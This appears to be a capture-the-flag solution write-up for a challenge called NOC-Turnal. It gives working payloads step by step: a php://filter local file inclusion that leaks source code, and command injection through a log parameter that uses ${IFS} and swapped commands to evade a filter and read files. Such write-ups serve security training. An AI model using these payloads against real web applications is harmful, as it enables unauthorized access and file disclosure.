# Solution for NOC-Turnal

## 1. Source Code Disclosure
Analyze the main dashboard and identify the `view` parameter. Use the `php://filter` wrapper to bypass the `../` blacklist and leak the source code of the modules.
* **Target:** `?view=php://filter/convert.base64-encode/resource=alerts.php`
* ![Step 1: LFI Leak](step1_lfi_leak.png)

## 2. Hidden Path Discovery
Decode the Base64 response to find Dave's hidden developer comments. This reveals the location of the legacy admin panel.
* **Hint Found:** `/admin-noc-ops/admin.php`
* ![Step 2: Decoding Hint](step2_discovery-a.png)
* ![Step 2: Getting Admin Panel Path](step2_discovery-b.png)

## 3. Command Injection & WAF Bypass
The `log` parameter allows command injection via `;`. An IDS blocks spaces and common commands (`ls`, `cat`, etc.), which can be bypassed using `${IFS}` for spaces, `dir` to list files, and `strings` to read them.
* **List Directory:** `?log=;dir${IFS}/`
* ![Step 3: Command Injection](step3_cmdi.png)

## 4. RCE & Flag Retrieval
Read the hidden flag in the root directory using the WAF bypass.
* **Payload:** `?log=;strings${IFS}/9283746501_flag.txt`
* ![Step 4: Flag Retrieval](step4_getflag.png)